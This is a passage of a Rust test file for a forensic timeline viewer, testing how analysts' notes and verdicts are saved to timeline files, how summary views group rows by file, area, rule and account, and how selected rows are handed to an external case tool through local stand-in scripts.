    let w = Win::open(StartOptions { timelines: vec![p], filters: vec!["hunt=flagged".to_string()], row: Some(21), ..Default::default() });
    assert_eq!(w.cursor(), None);
    assert_eq!(w.banner_codes(), vec![ErrorCode::WindowRowNotFound]);
}

// ------------------------------------------------------------------ marks and notes

#[test]
fn a_note_typed_is_written_when_the_box_is_left() {
    let (mut w, p) = Win::on("note_blur", 40);
    w.click_row(11);
    w.focus(note_box());
    w.text("seen in the proxy log, too");
    assert!(marks_in(&p)[11].1.is_empty(), "not at every key");
    w.unfocus();
    w.written();
    assert_eq!(marks_in(&p)[11].1, "seen in the proxy log, too");
    assert_eq!(marks_in(&p).iter().filter(|m| !m.1.is_empty()).count(), 1);
}

#[test]
fn a_note_being_typed_goes_to_its_own_row_when_another_row_is_picked() {
    let (mut w, p) = Win::on("note_pick", 40);
    w.click_row(5);
    w.focus(note_box());
    w.text("first thought");
    // without leaving the box: another row is clicked
    w.click_row(9);
    w.written();
    assert_eq!(w.cursor(), Some(9));
    let m = marks_in(&p);
    assert_eq!(m[5].1, "first thought", "the note is on the row it was typed on");
    assert_eq!(m[9].1, "", "and not on the row picked next");
    assert_eq!(w.app.note, "", "the box now shows the note of the new row");
}

#[test]
fn a_note_being_typed_goes_to_its_own_row_when_a_key_moves_the_row() {
    let (mut w, p) = Win::on("note_key", 40);
    w.click_row(5);
    w.focus(note_box());
    w.text("typed");
    w.unfocus();
    w.app.note.push_str(" and more");
    w.key(Key::J);
    w.written();
    assert_eq!(marks_in(&p)[5].1, "typed and more");
    assert_eq!(marks_in(&p)[6].1, "");
}

#[test]
fn a_note_being_typed_survives_a_change_of_filter() {
    let (mut w, p) = Win::on("note_filter", 200);
    w.click_row(5);
    w.focus(note_box());
    w.text("half a sent");
    // the filter changes under the box, and leaves the row out
    w.app.expr = "key0150".to_string();
    w.app.refilter();
    w.settle();
    assert_eq!(w.app.shown_len(), 1);
    assert_eq!(w.app.note, "half a sent", "what was typed is still in the box");
    assert_eq!(w.cursor(), Some(5), "and the box is still of the same row");
    w.text("ence");
    assert_eq!(w.app.note, "half a sentence", "and typing goes on");
    w.unfocus();
    w.written();
    let m = marks_in(&p);
    assert_eq!(m[5].1, "half a sentence");
    assert_eq!(m[150].1, "", "the row the filter left is not given the note");
}

#[test]
fn a_note_being_typed_survives_a_change_of_time_range_and_of_view() {
    let (mut w, p) = Win::on("note_range", 200);
    w.click_row(5);
    w.focus(note_box());
    w.text("kept");
    let t0 = w.app.t.rows[0].secs;
    w.app.do_action(Action::Range(Some(t0 + 6000), None));
    w.app.do_action(Action::View(View::Files));
    w.frame();
    w.app.do_action(Action::View(View::Areas));
    w.settle();
    w.app.do_action(Action::View(View::Timeline));
    w.frame();
    assert_eq!(w.app.note, "kept");
    w.app.closing();
    assert_eq!(marks_in(&p)[5].1, "kept");
}

#[test]
fn a_note_being_typed_is_written_before_the_table_is_replaced() {
    let (mut w, p) = Win::on("note_replace", 40);
    let d = dir("win_note_replace_other");
    let other = write(&d, "other.csv", &body(15, "\n"));
    w.click_row(5);
    w.focus(note_box());
    w.text("before the other timeline opened");
    w.app.do_action(Action::Open(vec![other.clone()]));
    w.settle();
    w.written();
    assert_eq!(w.app.t.rows.len(), 15);
    assert_eq!(marks_in(&p)[5].1, "before the other timeline opened", "in the timeline it was typed on");
    assert!(marks_in(&other).iter().all(|m| m.1.is_empty()), "and not in the one opened");
    assert_eq!(w.app.note, "");
}

#[test]
fn a_note_being_typed_is_written_before_the_timeline_is_read_again() {
    let (mut w, p) = Win::on("note_reload", 40);
    w.click_row(5);
    w.focus(note_box());
    w.text("before reading again");
    w.app.reload();
    w.settle();
    w.written();
    assert_eq!(marks_in(&p)[5].1, "before reading again");
    assert_eq!(w.cursor(), Some(5), "the row is still the one in the detail");
    assert_eq!(w.app.note, "before reading again", "and its note is in the box");
}

#[test]
fn a_note_being_typed_is_written_when_the_window_closes() {
    let (mut w, p) = Win::on("note_close", 40);
    w.click_row(17);
    w.focus(note_box());
    w.text("the last thing typed");
    w.key_with(Key::Num2, ctrl());
    w.app.closing();
    assert_eq!(marks_in(&p)[17], (String::new(), "the last thing typed".to_string()));
}

#[test]
fn a_window_dropped_without_closing_still_writes_what_was_typed() {
    let (mut w, p) = Win::on("note_drop", 40);
    w.click_row(3);
    w.key(Key::Num1);
    w.focus(note_box());
    w.text("typed, then the window went");
    drop(w);
    assert_eq!(marks_in(&p)[3], ("confirmed".to_string(), "typed, then the window went".to_string()));
}

#[test]
fn a_note_is_one_line_however_it_was_typed() {
    let (mut w, p) = Win::on("note_lines", 40);
    w.click_row(2);
    w.app.note = "one\r\ntwo\nthree, with a \"quote\"".to_string();
    w.app.commit_note();
    w.written();
    assert_eq!(marks_in(&p)[2].1, "one two three, with a \"quote\"");
    // and the file is still a timeline of 40 rows
    assert_eq!(read(&[p]).rows.len(), 40);
}

#[test]
fn a_verdict_goes_on_every_row_picked_and_on_no_other() {
    let (mut w, p) = Win::on("many_verdict", 100);
    w.click_row(10);
    let at = w.row_pos(14);
    w.click_with(at, Modifiers { shift: true, ..Default::default() });
    let at = w.row_pos(20);
    w.click_with(at, ctrl());
    w.key(Key::Num2);
    w.written();
    assert_eq!(verdicts_in(&p).iter().map(|v| v.0).collect::<Vec<_>>(), vec![10, 11, 12, 13, 14, 20]);
    assert!(verdicts_in(&p).iter().all(|v| v.1 == "suspicious"));
    // some of them already have it: the key gives it to the rest instead of taking it off
    let at = w.row_pos(16);
    w.click_row(13);
    w.click_with(at, Modifiers { shift: true, ..Default::default() });
    w.key(Key::Num2);
    w.written();
    assert_eq!(verdicts_in(&p).iter().map(|v| v.0).collect::<Vec<_>>(), vec![10, 11, 12, 13, 14, 15, 16, 20]);
    // all of them have it: now it is taken off
    w.key(Key::Num2);
    w.written();
    assert_eq!(verdicts_in(&p).iter().map(|v| v.0).collect::<Vec<_>>(), vec![10, 11, 12, 20]);
}

#[test]
fn a_note_for_the_rows_picked_goes_on_every_one_of_them() {
    let (mut w, p) = Win::on("many_note", 100);
    w.click_row(10);
    let at = w.row_pos(13);
    w.click_with(at, Modifiers { shift: true, ..Default::default() });
    w.app.note_many = "the same burst".to_string();
    w.app.note_all();
    w.written();
    let m = marks_in(&p);
    assert_eq!(m.iter().enumerate().filter(|(_, m)| !m.1.is_empty()).map(|(i, _)| i).collect::<Vec<_>>(), vec![10, 11, 12, 13]);
    assert!(m[10..=13].iter().all(|m| m.1 == "the same burst" && m.0.is_empty()));
    assert_eq!(w.app.note_many, "");
    assert_eq!(w.app.note, "the same burst", "the box of the row in the detail shows it");
}

#[test]
fn every_row_shown_can_be_picked_and_marked_at_once() {
    let (mut w, p) = Win::on("many_all", 120);
    w.app.expr = "hunt=significant".to_string();
    w.app.refilter();
    w.settle();
    w.app.do_action(Action::SelectAll);
    assert_eq!(w.app.selected.len(), 12);
    w.key(Key::Num1);
    w.written();
    let v = verdicts_in(&p);
    assert_eq!(v.len(), 12);
    assert!(v.iter().all(|(i, word)| i % 10 == 3 && word == "confirmed"), "{v:?}");
}

#[test]
fn marks_land_on_the_right_row_with_a_filter_and_the_newest_first() {
    let (mut w, p) = Win::on("marks_order", 200);
    w.app.do_action(Action::Order);
    w.app.expr = "hunt=flagged .svc".to_string();
    w.app.refilter();
    w.settle();
    // what is on the screen, top down: the flagged .svc rows from the last to the first
    let expected: Vec<u32> = (0..200u32).rev().filter(|i| matches!(i % 10, 3 | 7) && i % 3 != 0).collect();
    assert_eq!((0..w.app.shown_len()).map(|p| w.app.row_at(p)).collect::<Vec<_>>(), expected);
    w.click_row(0);
    w.key(Key::Num1);
    w.click_row(5);
    w.key(Key::Num3);
    w.written();
    assert_eq!(verdicts_in(&p), vec![(expected[5] as usize, "benign".to_string()), (expected[0] as usize, "confirmed".to_string())]);
    // and the rows of the file are otherwise byte for byte what they were
    let before = body(200, "\n");
    let after = std::fs::read_to_string(&p).unwrap();
    for (i, (a, b)) in before.lines().zip(after.lines()).enumerate() {
        if i == 0 || verdicts_in(&p).iter().any(|v| v.0 + 1 == i) {
            continue;
        }
        assert_eq!(a, b, "line {i}");
    }
}

#[test]
fn marks_in_two_timelines_go_each_to_its_own_file() {
    let d = dir("win_two_marks");
    let a = write(&d, "a.csv", &body(20, "\n"));
    let later: String = body(20, "\n").replace("2026-11-03T", "2026-11-04T");
    let b = write(&d, "b.csv", &later);
    let mut w = Win::open(StartOptions { timelines: vec![a.clone(), b.clone()], ..Default::default() });
    assert_eq!(w.app.shown_len(), 40);
    w.click_row(3);
    w.key(Key::Num1);
    w.click_row(22);
    w.key(Key::Num2);
    w.written();
    assert_eq!(verdicts_in(&a), vec![(3, "confirmed".to_string())]);
    assert_eq!(verdicts_in(&b), vec![(2, "suspicious".to_string())]);
}

#[test]
fn marks_made_just_before_closing_are_in_the_file() {
    let (mut w, p) = Win::on("marks_close", 50);
    for place in [1usize, 2, 3, 4, 5, 6] {
        w.click_row(place);
        w.key(Key::Num1);
    }
    w.app.closing();
    assert_eq!(verdicts_in(&p).len(), 6);
}

#[cfg(unix)]
#[test]
fn a_write_that_fails_keeps_the_mark_says_so_and_is_tried_again() {
    use std::os::unix::fs::PermissionsExt;
    let (mut w, p) = Win::on("marks_fail", 30);
    let folder = p.parent().unwrap().to_path_buf();
    w.click_row(4);
    // the folder no longer takes the temporary file the marks are written through
    std::fs::set_permissions(&folder, std::fs::Permissions::from_mode(0o555)).unwrap();
    w.key(Key::Num1);
    w.written();
    let codes = w.banner_codes();
    std::fs::set_permissions(&folder, std::fs::Permissions::from_mode(0o755)).unwrap();
    assert!(codes.contains(&ErrorCode::MarksSaveFailed) || codes.contains(&ErrorCode::MarksReadOnly), "{codes:?}");
    assert_eq!(w.app.unsaved(), 1);
    assert_eq!(w.app.t.mark(4).verdict, "confirmed", "the window still shows the mark");
    assert!(verdicts_in(&p).is_empty(), "the file was not touched");
    assert!(w.app.banners.iter().any(|b| b.fix == Some(Fix::SaveAgain)));
    w.app.save_again();
    w.written();
    assert_eq!(w.app.unsaved(), 0);
    assert_eq!(verdicts_in(&p), vec![(4, "confirmed".to_string())]);
}

#[cfg(unix)]
#[test]
fn marks_a_write_failed_to_save_are_carried_over_a_read_again() {
    use std::os::unix::fs::PermissionsExt;
    let (mut w, p) = Win::on("marks_carry", 30);
    let folder = p.parent().unwrap().to_path_buf();
    w.click_row(9);
    std::fs::set_permissions(&folder, std::fs::Permissions::from_mode(0o555)).unwrap();
    w.key(Key::Num3);
    w.written();
    std::fs::set_permissions(&folder, std::fs::Permissions::from_mode(0o755)).unwrap();
    assert_eq!(w.app.unsaved(), 1);
    w.app.reload();
    w.settle();
    w.written();
    assert_eq!(w.app.unsaved(), 0);
    assert_eq!(w.app.t.mark(9).verdict, "benign");
    assert_eq!(verdicts_in(&p), vec![(9, "benign".to_string())]);
}

#[test]
fn a_timeline_another_program_wrote_is_err_table_changed_on_disk_with_a_way_out() {
    let (mut w, p) = Win::on("changed", 30);
    w.click_row(2);
    // another program adds a row
    let mut text = std::fs::read_to_string(&p).unwrap();
    text.push_str(&row("2026-11-03T00:30:00Z", &R { path: "etc/added.svc", ..Default::default() }));
    text.push('\n');
    std::fs::write(&p, text).unwrap();
    w.time += 3.0;
    w.frame();
    assert_eq!(w.banner_codes(), vec![ErrorCode::TableChangedOnDisk]);
    assert_eq!(w.app.banners[0].fix, Some(Fix::Reload));
    w.time += 3.0;
    w.frame();
    assert_eq!(w.app.banners.len(), 1, "said once");
    w.app.reload();
    w.settle();
    assert_eq!(w.app.t.rows.len(), 31);
    assert!(w.app.banners.is_empty(), "the banner goes with the reading");
    assert_eq!(w.cursor(), Some(2), "the row in the detail is the same row");
}

#[test]
fn the_window_s_own_writes_are_not_taken_for_another_program_s() {
    let (mut w, _) = Win::on("own_write", 30);
    w.click_row(2);
    w.key(Key::Num1);
    w.written();
    w.time += 3.0;
    w.frame();
    w.time += 3.0;
    w.frame();
    assert!(w.app.banners.is_empty(), "{:?}", w.banner_codes());
}

#[test]
fn a_mark_on_a_row_another_program_rewrote_is_err_marks_file_changed_and_nothing_is_written() {
    let (mut w, p) = Win::on("changed_row", 30);
    // another program rewrites the rows: the fifth is no longer the row the window read
    let text = std::fs::read_to_string(&p).unwrap().replace("key0004", "other004");
    std::fs::write(&p, &text).unwrap();
    w.click_row(4);
    w.key(Key::Num1);
    w.written();
    assert!(w.banner_codes().contains(&ErrorCode::MarksFileChanged), "{:?}", w.banner_codes());
    assert_eq!(std::fs::read_to_string(&p).unwrap(), text, "the file is as the other program left it");
    assert_eq!(w.app.unsaved(), 1);
}

// ------------------------------------------------------------------ the other views

/// What the lines of the summary shown say.
struct Said {
    computer: String,
    area: String,
    user: String,
    path: String,
    rule: String,
    rows: u32,
}

fn lines(w: &Win) -> Vec<Said> {
    let by = w.app.groups_by.expect("a summary is shown");
    w.app.groups.iter().map(|g| (g.line(&w.app.t, by), g.rows)).map(|(l, rows)| Said { computer: l.computer.to_string(), area: l.area.to_string(), user: l.user.to_string(), path: l.path.to_string(), rule: l.rule.to_string(), rows }).collect()
}

#[test]
fn the_files_view_sums_the_rows_shown_by_file_or_folder_and_enter_shows_the_rows_of_one() {
    let d = dir("win_files");
    let mut text = body(60, "\n");
    for i in 0..9 {
        text.push_str(&row(&format!("2026-11-03T02:0{i}:00Z"), &R { path: "etc/systemd/system/sync.service", key: &format!("v{i}"), ..Default::default() }));
        text.push('\n');
    }
    let p = write(&d, "t.csv", &text);
    let mut w = Win::open(StartOptions { timelines: vec![p], view: View::Files, ..Default::default() });
    w.settle();
    assert_eq!(w.app.groups_by, Some(GroupBy::Files(Level::File)), "each file by itself, when nothing says otherwise");
    assert_eq!(w.app.groups.iter().map(|g| g.rows).sum::<u32>(), 69, "every row is in one line");
    assert_eq!(w.app.groups.len(), 61, "the sixty files of one row, and the unit");
    let g = w.app.groups[0];
    let first = &lines(&w)[0];
    assert_eq!((first.computer.as_str(), first.area.as_str(), first.path.as_str(), first.rows), ("WS01", "ssh", "etc/systemd/system/sync.service", 9), "the line with most rows is first");
    assert_eq!((g.files, g.deleted), (1, 0));
    assert_eq!(w.app.groups_most, 9);
    // one component: everything is under etc, on each computer
    w.app.do_action(Action::Level(Level::Depth(1)));
    w.settle();
    assert_eq!(lines(&w).iter().map(|l| (l.computer.clone(), l.path.clone(), l.rows)).collect::<Vec<_>>(), [("WS01".to_string(), "etc".to_string(), 39), ("SRV01".to_string(), "etc".to_string(), 30)]);
    assert_eq!(w.app.groups[0].files, 31, "thirty files of the suite and the unit");
    assert_eq!(lines(&w)[0].area, "", "a folder with rows of several areas names none");
    // two components
    w.app.do_action(Action::Level(Level::Depth(2)));
    w.settle();
    assert_eq!(lines(&w).iter().map(|l| (l.computer.clone(), l.path.clone(), l.rows)).collect::<Vec<_>>(), [("WS01".to_string(), "etc/vendor".to_string(), 30), ("SRV01".to_string(), "etc/vendor".to_string(), 30), ("WS01".to_string(), "etc/systemd".to_string(), 9)]);
    // the time range narrows what is counted
    let t0 = w.app.t.rows[0].secs;
    w.app.do_action(Action::Range(Some(t0 + 7200), None));
    w.settle();
    assert_eq!(w.app.groups.len(), 1);
    w.key(Key::J);
    assert_eq!(w.app.group_picked, Some(0));
    w.key(Key::Enter);
    w.settle();
    assert_eq!(w.app.view, View::Timeline);
    assert_eq!(w.app.expr, "path^etc/systemd computer=WS01");
    assert_eq!(w.app.shown_len(), 9);
    let picked = w.cursor().expect("the first of its rows is picked");
    assert_eq!(w.app.t.name(&w.app.t.rows[picked as usize]), "etc/systemd/system/sync.service");
}

#[test]
fn the_areas_view_sums_by_area_of_each_computer() {
    let (mut w, _) = Win::on("areas", 60);
    w.key(Key::A);
    w.settle();
    assert_eq!((w.app.view, w.app.groups_by), (View::Areas, Some(GroupBy::Areas)));
    assert_eq!(w.app.groups.iter().map(|g| g.rows).sum::<u32>(), 60);
    // a line of the summary is the rows of one area on one computer
    let want = |c: &str, a: &str| (0..60usize).filter(|i| (if i % 2 == 0 { "WS01" } else { "SRV01" }) == c && ["systemd", "cron", "ssh", "systemd", "shell"][i % 5] == a).count() as u32;
    let said = lines(&w);
    assert_eq!(said.len(), 8);
    for l in &said {
        assert_eq!(l.rows, want(&l.computer, &l.area), "{} {}", l.computer, l.area);
        assert_eq!((l.path.as_str(), l.user.as_str()), ("", ""), "an area is no file and no account");
    }
    // the accounts each area concerns: alice and bob
    assert!(w.app.groups.iter().all(|g| g.extra[0] == 2 && g.files == g.rows));
    w.key(Key::J);
    w.key(Key::J);
    w.key(Key::K);
    w.key(Key::ArrowDown);
    assert_eq!(w.app.group_picked, Some(1));
    let (g, area, computer) = (w.app.groups[1], said[1].area.clone(), said[1].computer.clone());
    w.key(Key::Space);
    w.settle();
    assert_eq!(w.app.view, View::Timeline);
    assert_eq!(w.app.expr, format!("area={area} computer={computer}"));
    assert_eq!(w.app.shown_len() as u32, g.rows, "the rows of that line and no other");
}

#[test]
fn the_rules_view_lists_the_rules_that_fired() {
    let (mut w, _) = Win::on("rules", 60);
    w.key(Key::R);
    w.settle();
    assert_eq!((w.app.view, w.app.groups_by), (View::Rules, Some(GroupBy::Rules)));
    let said = lines(&w);
    assert_eq!(said.iter().map(|l| (l.rule.as_str(), l.rows, l.computer.as_str())).collect::<Vec<_>>(), [("LNX-RUNS-FROM-TEMP", 6, ""), ("LNX-USER-CRONTAB", 6, "")], "one row in ten for each rule, counted over both computers");
    // rows 3, 13, 23... are of SRV01 alone: odd rows
    assert!(w.app.groups.iter().all(|g| g.extra[0] == 1 && g.flagged == 6 && g.files == 6));
    w.key(Key::End);
    w.key(Key::J);
    w.key(Key::J);
    w.key(Key::Enter);
    w.settle();
    assert_eq!((w.app.view, w.app.shown_len()), (View::Timeline, 6));
    assert_eq!(w.app.expr, "rule=LNX-USER-CRONTAB");
    assert_eq!(w.cursor(), Some(7), "the first row the rule fired on is picked");
}

#[test]
fn the_users_view_sums_what_each_account_has() {
    let d = dir("win_users");
    let mut text = body(60, "\n");
    // rows that concern no account, and what carol has: a key, a sudo rule and an at job
    for i in 0..3 {
        text.push_str(&row(&format!("2026-11-03T03:0{i}:00Z"), &R { user: "", area: "network", path: "etc/hosts", ..Default::default() }));
        text.push('\n');
    }
    for (i, area) in ["keys", "sudo", "at"].iter().enumerate() {
        text.push_str(&row(&format!("2026-11-03T04:0{i}:00Z"), &R { user: "carol", area, path: &format!("home/carol/{area}"), ..Default::default() }));
        text.push('\n');
    }
    let p = write(&d, "t.csv", &text);
    let mut w = Win::open(StartOptions { timelines: vec![p], ..Default::default() });
    w.key(Key::U);
    w.settle();
    assert_eq!((w.app.view, w.app.groups_by), (View::Users, Some(GroupBy::Users)));
    let said = lines(&w);
    assert_eq!(said.iter().map(|l| (l.computer.as_str(), l.user.as_str(), l.rows)).collect::<Vec<_>>(), [("SRV01", "bob", 20), ("WS01", "bob", 20), ("WS01", "alice", 10), ("SRV01", "alice", 10), ("WS01", "carol", 3)]);
    assert_eq!(w.app.groups.iter().map(|g| g.rows).sum::<u32>(), 63, "the three rows of etc/hosts concern no account");
    assert_eq!(w.app.groups[4].extra, [1, 1, 1, 0], "carol: a key, a sudo rule, something scheduled, no shell file");
    w.app.do_action(Action::GroupPick(4));
    w.settle();
    assert_eq!(w.app.expr, "user=carol computer=WS01");
    assert_eq!((w.app.view, w.app.shown_len()), (View::Timeline, 3));
}

#[test]
fn the_summaries_say_why_they_are_empty() {
    // no rule fired, and no row concerns an account: the two views have no line, and
    // neither the keys nor Enter do anything
    let d = dir("win_empty_summaries");
    let text = format!("{}\n{}\n", header(), row("2026-11-03T00:00:00Z", &R { user: "", ..Default::default() }));
    let p = write(&d, "t.csv", &text);
    let mut w = Win::open(StartOptions { timelines: vec![p], ..Default::default() });
    for (key, view) in [(Key::R, View::Rules), (Key::U, View::Users)] {
        w.key(key);
        w.settle();
        assert_eq!(w.app.view, view);
        assert!(w.app.groups.is_empty());
        w.key(Key::J);
        w.key(Key::Enter);
        assert_eq!((w.app.view, w.app.group_picked), (view, None));
    }
    w.key(Key::P);
    w.settle();
    assert_eq!((w.app.view, w.app.groups.len()), (View::Files, 1));
    w.key(Key::T);
    assert_eq!(w.app.view, View::Timeline);
}

#[test]
fn a_summary_is_ordered_by_what_was_asked() {
    let (mut w, _) = Win::on("groups_sort", 120);
    w.key(Key::P);
    w.app.do_action(Action::Level(Level::File));
    w.settle();
    for order in Order::ALL {
        w.app.do_action(Action::GroupOrder(order));
        w.frame();
        let g = &w.app.groups;
        assert_eq!((g.len(), groups::listed(&w.app)), (120, 120));
        let sorted = match order {
            Order::Rows => g.windows(2).all(|p| p[0].rows >= p[1].rows),
            Order::Files => g.windows(2).all(|p| p[0].files >= p[1].files),
            Order::Deleted => g.windows(2).all(|p| p[0].deleted >= p[1].deleted),
            Order::Flagged => g.windows(2).all(|p| p[0].flagged >= p[1].flagged),
            Order::Last => g.windows(2).all(|p| p[0].last >= p[1].last),
            Order::First => g.windows(2).all(|p| p[0].first <= p[1].first),
        };
        assert!(sorted, "{order:?}");
    }
    // the order chosen is the order of a summary asked for afterwards
    w.app.do_action(Action::GroupOrder(Order::Last));
    w.key(Key::A);
    w.settle();
    assert!(!w.app.groups.is_empty() && w.app.groups.windows(2).all(|p| p[0].last >= p[1].last));
}

#[test]
fn a_summary_follows_the_filters_and_says_when_nothing_passes() {
    let (mut w, _) = Win::on("groups_filter", 100);
    w.key(Key::A);
    w.settle();
    assert_eq!(w.app.groups.iter().map(|g| g.rows).sum::<u32>(), 100);
    w.app.expr = "hunt=flagged".to_string();
    w.app.refilter();
    w.settle();
    assert_eq!(w.app.groups.iter().map(|g| g.rows).sum::<u32>(), 20, "only the rows shown are summed");
    assert!(w.app.groups.iter().all(|g| g.flagged == g.rows));
    w.app.expr = "nothing-has-this-name".to_string();
    w.app.refilter();
    w.settle();
    assert!(w.app.groups.is_empty());
    // no line to pick: the keys do nothing and nothing panics
    w.key(Key::J);
    w.key(Key::Enter);
    assert_eq!((w.app.view, w.app.group_picked), (View::Areas, None));
}

#[test]
fn a_line_whose_name_no_filter_can_say_shows_its_first_row() {
    let d = dir("win_groups_quote");
    let text = format!("{}\n{}\n{}\n", header(), row("2026-11-03T00:00:00Z", &R { path: "etc/a", ..Default::default() }), row("2026-11-03T00:01:00Z", &R { path: "etc/say \"\"hi\"\"", ..Default::default() }));
    let p = write(&d, "t.csv", &text);
    let mut w = Win::open(StartOptions { timelines: vec![p], view: View::Files, files_level: Some(Level::File), ..Default::default() });
    w.settle();
    let i = lines(&w).iter().position(|l| l.path.contains('"')).expect("the file with a quote in its name");
    w.app.do_action(Action::GroupPick(i));
    w.settle();
    assert_eq!(w.app.view, View::Timeline);
    assert_eq!(w.app.expr, "", "no filter was written");
    assert_eq!(w.cursor(), Some(1), "its first row is picked");
    assert!(w.app.toast.as_ref().is_some_and(|t| t.0.contains("cannot be written as a filter")));
}

// ------------------------------------------------------------------ the strip

#[test]
fn the_strip_counts_every_row_that_passes_the_filters() {
    let (mut w, _) = Win::on("strip_counts", 500);
    let all = |d: &Density| d.bins.iter().map(|b| *b as u64).sum::<u64>() + d.before + d.after + d.no_time;
    assert_eq!(all(&w.app.density), 500);
    assert!(w.app.density.flagged.iter().map(|b| *b as u64).sum::<u64>() <= 100);
    w.app.expr = "hunt=flagged".to_string();
    w.app.refilter();
    w.settle();
    assert_eq!(all(&w.app.density), 100);
    w.app.do_action(Action::Span(SpanMode::Whole));
    w.settle();
    assert_eq!(w.app.density.before + w.app.density.after, 0, "the whole span leaves no row outside");
    assert_eq!(all(&w.app.density), 100);
    let (a, b) = (w.app.density.from + 600, w.app.density.from + 1800);
    w.app.do_action(Action::Span(SpanMode::Custom(a, b)));
    w.settle();
    assert!(w.app.density.before > 0 && w.app.density.after > 0, "a zoom says what lies beyond its ends");
    assert_eq!(all(&w.app.density), 100);
}

#[test]
fn rows_with_no_time_are_counted_apart_and_never_in_a_range() {
    let d = dir("win_no_time");
    let mut text = body(20, "\n");
    text.push_str(&row("not a time", &R { path: "etc/odd.svc", ..Default::default() }));
    text.push('\n');
    let p = write(&d, "t.csv", &text);
    let mut w = Win::open(StartOptions { timelines: vec![p], ..Default::default() });
    assert_eq!(w.app.shown_len(), 21);
    assert_eq!(w.app.density.no_time, 1);
    assert_eq!(w.app.warnings.len(), 1);
    assert_eq!(w.app.warnings[0].code, ErrorCode::TableRowTime);
    let t0 = w.app.t.span.unwrap().0;
    w.app.do_action(Action::Range(Some(t0), None));
    assert_eq!(w.app.shown_len(), 20);
    // it is a row like any other to pick and mark
    w.app.do_action(Action::Range(None, None));
    let place = (0..21).find(|p| !w.app.t.rows[w.app.row_at(*p) as usize].has_time()).unwrap();
    w.click_row(place);
    w.key(Key::Num2);
    w.written();
    assert_eq!(w.app.t.marked(), 1);
}

// ------------------------------------------------------------------ agentc00pr

#[cfg(unix)]
fn stand_in(dir: &Path, script: &str) -> PathBuf {
    use std::os::unix::fs::PermissionsExt;
    let exe = dir.join("agentc00pr");
    std::fs::write(&exe, format!("#!/bin/sh\n{script}\n")).unwrap();
    std::fs::set_permissions(&exe, std::fs::Permissions::from_mode(0o755)).unwrap();
    exe
}

#[cfg(unix)]
#[test]
fn rows_picked_are_handed_to_agentc00pr_as_it_names_them() {
    let (mut w, p) = Win::on("agent_rows", 40);
    let d = p.parent().unwrap().to_path_buf();
    let log = d.join("calls.log");
    // it records what it was called with, and keeps the rows it was given
    let exe = stand_in(&d, &format!("echo \"$@\" >> '{log}'\nwhile [ $# -gt 0 ]; do if [ \"$1\" = --events-file ]; then cp \"$2\" '{rows}'; fi; shift; done", log = log.display(), rows = d.join("rows.svc").display()));
    let case = d.join("case");
    std::fs::create_dir_all(&case).unwrap();
    w.app.agent_go(exe, case.to_string_lossy().to_string(), None, vec![3, 7]);
    w.until("agentc00pr started", |a| !a.agent_working);
    w.until("the rows it was given", |_| d.join("rows.svc").is_file());
    assert!(w.app.banners.is_empty(), "{:?}", w.app.banners.iter().map(|b| &b.text).collect::<Vec<_>>());
    assert!(w.app.toast.as_ref().is_some_and(|t| t.0.contains("2 row(s)")));
    let calls = std::fs::read_to_string(&log).unwrap();
    let mut lines = calls.lines();
    let add = lines.next().unwrap();
    assert!(add.starts_with(&format!("--case {} --add ", case.display())) && add.ends_with("timeline.csv --scan"), "{add}");
    let open = lines.next().unwrap();
    assert!(open.starts_with(&format!("--case {} --panel investigate --load-all --events-file ", case.display())), "{open}");
    let rows = std::fs::read_to_string(d.join("rows.svc")).unwrap();
    assert_eq!(rows, "2026-11-03 00:03:00,etc/vendor/suite/conf.d/key0003.run,ExecStart,SRV01,etc:systemd,target_id=1003; machine=ws01\n2026-11-03 00:07:00,etc/vendor/suite/conf.d/key0007.svc,ExecStart,SRV01,etc:ssh,target_id=1007; machine=ws01");
    // and those lines, given back to a window, name those two rows and no other
    let named = crate::sheet::agentlink::named(&rows.lines().map(str::to_string).collect::<Vec<_>>(), None).unwrap();
    let back = Win::open(StartOptions { timelines: vec![p], events: named, ..Default::default() });
    assert_eq!((0..back.app.shown_len()).map(|p| back.app.row_at(p)).collect::<Vec<_>>(), vec![3, 7]);
}

#[cfg(unix)]
#[test]
fn what_agentc00pr_refuses_is_said_with_its_code() {
    let (mut w, p) = Win::on("agent_refused", 10);
    let d = p.parent().unwrap().to_path_buf();
    let exe = stand_in(&d, "echo 'the case is of another version' >&2\nexit 3");
    w.app.agent_go(exe, d.join("case").to_string_lossy().to_string(), None, Vec::new());
    w.until("agentc00pr answered", |a| !a.agent_working);
    assert_eq!(w.banner_codes(), vec![ErrorCode::AgentRefused]);
    assert!(w.app.banners[0].text.contains("the case is of another version"), "{}", w.app.banners[0].text);
}

#[cfg(unix)]
#[test]
fn a_case_open_in_agentc00pr_s_own_window_is_err_agent_case_open_elsewhere() {
    let (mut w, p) = Win::on("agent_elsewhere", 10);
    let d = p.parent().unwrap().to_path_buf();
    let exe = stand_in(&d, "echo 'the case is being processed by the window'\nexit 1");
    w.app.agent_go(exe, d.join("case").to_string_lossy().to_string(), None, Vec::new());
    w.until("agentc00pr answered", |a| !a.agent_working);
    assert_eq!(w.banner_codes(), vec![ErrorCode::AgentCaseOpenElsewhere]);
}

#[test]
fn an_agentc00pr_that_cannot_be_started_is_err_agent_start_failed() {
    let (mut w, p) = Win::on("agent_start", 10);
    let d = p.parent().unwrap().to_path_buf();
    w.app.agent_go(d.join("no-such-program"), d.join("case").to_string_lossy().to_string(), None, Vec::new());
    w.until("the start failed", |a| !a.agent_working);
    assert_eq!(w.banner_codes(), vec![ErrorCode::AgentStartFailed]);
}

#[test]
fn more_rows_than_agentc00pr_takes_is_err_agent_too_many_rows() {
    let (mut w, _) = Win::on("agent_many", 2100);
    w.app.do_action(Action::SelectAll);
    assert_eq!(w.app.selected.len(), 2100);
    let rows = w.app.targets();
    w.app.agent(rows);
    assert_eq!(w.banner_codes(), vec![ErrorCode::AgentTooManyRows]);
    assert!(w.app.dialog.is_none() && !w.app.agent_working);
}

#[cfg(unix)]
#[test]
fn the_dialog_lists_the_cases_agentc00pr_has_and_says_when_it_cannot() {
    let (mut w, p) = Win::on("agent_dialog", 10);
    let d = p.parent().unwrap().to_path_buf();
    let exe = stand_in(&d, "echo 'intrusion-2026   /cases/intrusion-2026  \u{b7}  2 evidence, 5 timelines'\necho 'lab   /cases/lab  \u{b7}  1 evidence'");
    w.app.dialog = Some(dialogs::Dialog::Agent(dialogs::AgentDialog { exe: exe.clone(), rows: Vec::new(), cases: Vec::new(), listing: true, pick: None, new_name: String::new(), new_folder: String::new(), error: None }));
    let _ = w.app.tx.send(Msg::Cases(crate::sheet::agentlink::cases(&exe)));
    w.frame();
    let Some(dialogs::Dialog::Agent(dlg)) = &w.app.dialog else { panic!("the dialog") };
